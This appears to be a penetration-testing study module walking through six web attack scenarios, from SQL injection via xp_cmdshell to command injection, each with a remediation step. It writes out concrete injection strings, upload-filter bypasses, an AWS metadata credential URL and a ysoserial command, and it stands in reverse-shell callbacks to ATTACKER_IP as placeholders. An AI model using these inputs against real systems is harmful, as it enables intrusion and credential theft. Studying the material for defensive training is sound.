# Web & Initial Access Exploitation Scenarios (Scenarios 7–12)

**Difficulty**: Intermediate  
**Prerequisites**: [Web Application Security](../05-web-pentesting/09-other-web-vulnerabilities.md), [Reverse Shells](../06-exploitation/03-reverse-shells.md)  
**Estimated Study Time**: 3.5 hours  

---

## Scenario 7: SQL Injection to Remote Code Execution via `xp_cmdshell`
* **Scenario Context**: An internal ASP.NET web app on Port 8080 uses a backend Microsoft SQL Server.
* **Reconnaissance & Identification**:
  Testing search parameter: `GET /search.aspx?id=1'` produces a SQL Server syntax error.
* **Attack Chain**:
  1. Confirm injection: `1; EXEC sp_configure 'show advanced options', 1; RECONFIGURE;--`.
  2. Enable `xp_cmdshell`: `1; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;--`.
  3. Execute reverse shell:
     ```sql
     1; EXEC xp_cmdshell '[REVERSE-SHELL PAYLOAD OMITTED: Connects back to ATTACKER_IP:ATTACKER_PORT]';--
     ```
* **Remediation**: Use parameterized queries / prepared statements; disable `xp_cmdshell`.

---

## Scenario 8: File Upload Filter Bypass Leading to Web Shell
* **Scenario Context**: Profile image upload endpoint rejects `.php` files.
* **Reconnaissance & Identification**:
  Inspecting POST request in Burp Suite: `Content-Type: image/jpeg` is enforced, but extension validation is flawed.
* **Attack Chain**:
  1. Bypass MIME check: Keep `Content-Type: image/jpeg`.
  2. Bypass extension filter using alternative extensions: `.phtml`, `.php5`, `.phar`, or null byte injection (`[PAYLOAD_NAME].php%00.jpg`).
  3. Upload reverse shell payload and access uploaded path: `curl http://[TARGET_IP]:[TARGET_PORT]/uploads/[PAYLOAD_NAME].phtml`.
* **Remediation**: Validate file magic bytes, rename uploaded files randomly, and store outside web root.

---

## Scenario 9: SSRF Accessing Cloud Metadata Endpoint
* **Scenario Context**: Web application features an "Export PDF from URL" functionality.
* **Reconnaissance & Identification**:
  Submitting `http://127.0.0.1:80` renders internal administrative dashboard.
* **Attack Chain**:
  1. Query AWS/Cloud metadata endpoint:
     `http://169.254.169.254/latest/meta-data/iam/security-credentials/admin-role`
  2. Harvest temporary AWS AccessKeyId, SecretAccessKey, and Token.
  3. Authenticate via AWS CLI to dump S3 buckets and access internal infrastructure.
* **Remediation**: Enforce IMDSv2 requiring token headers; block RFC1918 and link-local IP addresses.

---

## Scenario 10: Broken Object Level Authorization (BOLA / IDOR)
* **Scenario Context**: User profile endpoint requests `GET /api/user/105`.
* **Reconnaissance & Identification**:
  Changing ID to `100` returns the profile of the system administrator without authorization checks.
* **Attack Chain**:
  1. Enumerate IDs from 1 to 200 using Burp Intruder.
  2. Extract admin API keys, password reset tokens, and personal identifying information (PII).
  3. Use admin API key to access privileged `/api/admin/execute` endpoint.
* **Remediation**: Implement strict object-level access checks matching session identity to object ownership.

---

## Scenario 11: Java Deserialization Leading to RCE
* **Scenario Context**: Enterprise application communicates over HTTP sending base64-encoded Java objects (`rO0AB...`).
* **Reconnaissance & Identification**:
  Cookie parameter starts with magic bytes `rO0AB` (Java Serialized Object).
* **Attack Chain**:
  1. Generate payload using `ysoserial`:
     ```bash
     java -jar ysoserial.jar CommonsCollections5 "[REVERSE-SHELL PAYLOAD OMITTED]" | base64 -w 0
     ```
  2. Inject payload into cookie header.
  3. Catch reverse shell on Kali listener.
* **Remediation**: Replace native Java serialization with safe serialization formats like JSON; upgrade vulnerable libraries.

---

## Scenario 12: Command Injection via Unsanitized Network Diagnostic Tool
* **Scenario Context**: Web interface includes a "Ping Diagnostic" tool taking an IP address input.
* **Reconnaissance & Identification**:
  Input: `127.0.0.1; whoami` -> Output displays `www-data`.
* **Attack Chain**:
  1. Test separators: `;`, `&&`, `|`, `$(whoami)`.
  2. Execute reverse shell: `127.0.0.1; [REVERSE-SHELL PAYLOAD OMITTED: Netcat/Bash callback to ATTACKER_IP:ATTACKER_PORT]`
* **Remediation**: Avoid system shell execution; use native programming language network libraries (e.g., Python `ping3` or socket libraries).
